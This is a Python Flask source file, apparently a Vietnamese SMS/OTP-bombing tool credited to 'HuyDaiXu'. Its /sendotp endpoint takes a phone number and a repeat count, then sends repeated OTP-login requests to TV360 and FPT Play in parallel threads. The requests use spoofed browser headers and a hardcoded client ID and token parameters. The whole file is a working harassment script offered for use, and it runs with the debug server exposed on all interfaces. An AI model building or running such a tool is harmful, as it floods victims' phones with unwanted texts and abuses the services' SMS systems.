from flask import Flask, request, jsonify
import requests
import time
import threading

app = Flask(__name__)

# ========== Các hàm gửi OTP riêng cho từng dịch vụ ==========
def send_tv360(sdt):
    """Trả về True nếu gửi thành công (HTTP 200)"""
    url = "https://m.tv360.vn/public/v1/auth/get-otp-login"
    headers = {
        "Host": "m.tv360.vn",
        "User-Agent": "Mozilla/5.0 (Linux; Android 11; SM-A105G Build/RP1A.200720.012) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Sec-Ch-Ua": '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
        "Content-Type": "application/json"
    }
    payload = {"msisdn": sdt}
    try:
        resp = requests.post(url, json=payload, headers=headers, timeout=10)
        return resp.status_code == 200
    except:
        return False

def send_fpt(sdt):
    """Trả về True nếu gửi thành công (HTTP 200)"""
    url = "https://api.fptplay.net/api/v7.1_w/account/otp/validate_user"
    params = {
        "st": "3wWxN4mYSCDj6ie-5wPRSQ",
        "e": "1780311635",
        "device": "Chrome(version%253A148.0.7778.178)",
        "drm": "1"
    }
    headers = {
        "Host": "api.fptplay.net",
        "Accept": "application/json",
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    }
    payload = {
        "phone": sdt,
        "client_id": "vKyPNd1iWHodQVknxcvZoWz74295wnk8",
        "type": "login_fpl",
        "mode": "interactive"
    }
    try:
        resp = requests.post(url, params=params, json=payload, headers=headers, timeout=10)
        return resp.status_code == 200
    except:
        return False

# ========== Endpoint chính ==========
@app.route('/')
def hi():
    return "Made By HuyDaiXu"

@app.route('/sendotp')
def send_otp():
    sdt = request.args.get('sdt')
    solan = int(request.args.get('solan', 1))
    delay = float(request.args.get('delay', 0))

    if not sdt:
        return jsonify({"success": False, "error": "Missing sdt"}), 400

    overall_success = True

    for i in range(solan):
        # Dùng 2 luồng gửi song song TV360 và FPT
        results = {"tv360": False, "fpt": False}

        def call_tv360():
            results["tv360"] = send_tv360(sdt)

        def call_fpt():
            results["fpt"] = send_fpt(sdt)

        t1 = threading.Thread(target=call_tv360)
        t2 = threading.Thread(target=call_fpt)

        t1.start()
        t2.start()

        t1.join()
        t2.join()

        # Chỉ thành công nếu CẢ HAI đều True
        if not (results["tv360"] and results["fpt"]):
            overall_success = False
            break

        if i < solan - 1 and delay > 0:
            time.sleep(delay)

    return jsonify({"success": overall_success}), 200 if overall_success else 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)